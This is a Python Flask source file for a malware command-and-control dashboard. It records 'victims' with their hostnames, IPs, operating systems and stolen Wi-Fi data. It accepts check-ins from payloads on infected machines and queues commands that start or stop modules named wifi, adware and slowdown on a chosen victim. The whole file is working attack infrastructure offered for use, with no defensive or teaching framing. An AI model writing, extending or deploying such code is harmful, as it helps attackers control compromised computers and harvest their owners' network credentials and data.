# dashboard/app.py
from flask import Flask, render_template, request, jsonify
import sqlite3
import os
import json
import datetime
from pathlib import Path

app = Flask(__name__)

# Database setup
DB_PATH = Path(__file__).parent / "database.db"

def init_db():
    if not DB_PATH.exists():
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute('''
            CREATE TABLE IF NOT EXISTS victims (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT UNIQUE,
                hostname TEXT,
                ip TEXT,
                os TEXT,
                last_seen TEXT,
                wifi_data TEXT,
                status TEXT DEFAULT 'active'
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT,
                module TEXT,
                action TEXT,          -- start / stop
                timestamp TEXT
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS checkins (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT,
                data TEXT,
                timestamp TEXT
            )
        ''')
        conn.commit()
        conn.close()

init_db()

@app.route('/')
def index():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    # Get all victims
    c.execute("SELECT * FROM victims ORDER BY last_seen DESC")
    victims = c.fetchall()
    
    # Get pending commands
    c.execute("SELECT * FROM commands ORDER BY timestamp DESC LIMIT 20")
    commands = c.fetchall()
    
    conn.close()
    
    return render_template('index.html', victims=victims, commands=commands)

# Payloads call this to check in / send data
@app.route('/checkin', methods=['POST'])
def checkin():
    data = request.json
    victim_id = data.get('victim_id') or data.get('hostname', 'unknown')
    wifi = data.get('wifi', [])
    
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    now = datetime.datetime.now().isoformat()
    c.execute('''
        INSERT OR REPLACE INTO victims 
        (victim_id, hostname, ip, os, last_seen, wifi_data, status)
        VALUES (?, ?, ?, ?, ?, ?, 'active')
    ''', (
        victim_id,
        data.get('hostname'),
        data.get('ip'),
        data.get('os'),
        now,
        json.dumps(wifi)
    ))

    # store raw checkin payload for live feed
    c.execute('''
        INSERT INTO checkins (victim_id, data, timestamp)
        VALUES (?, ?, ?)
    ''', (
        victim_id,
        json.dumps(data),
        now
    ))
    
    conn.commit()
    conn.close()
    
    return jsonify({"status": "ok", "message": "checked in"})

# Activate / deactivate a module on a victim
@app.route('/command', methods=['POST'])
def command():
    victim_id = request.form.get('victim_id')
    module = request.form.get('module')  # wifi, adware, slowdown, all
    action = request.form.get('action')  # start / stop

    if not all([victim_id, module, action]):
        return jsonify({"error": "missing params"}), 400

    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    now = datetime.datetime.now().isoformat()
    
    c.execute('''
        INSERT INTO commands (victim_id, module, action, timestamp)
        VALUES (?, ?, ?, ?)
    ''', (victim_id, module, action, now))
    
    conn.commit()
    conn.close()
    
    return jsonify({"status": "command queued"})



@app.route('/api/checkins', methods=['GET'])
def api_checkins():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()

    c.execute('''
        SELECT id, victim_id, data, timestamp
        FROM checkins
        ORDER BY timestamp DESC
        LIMIT 50
    ''')

    rows = c.fetchall()
    conn.close()

    checkins = [
        {
            "id": r[0],
            "victim_id": r[1],
            "data": json.loads(r[2]) if r[2] else {},
            "timestamp": r[3]
        }
        for r in rows
    ]

    return jsonify({"checkins": checkins})

if __name__ == '__main__':
    app.run(host='192.168.43.3', port=5000, debug=True)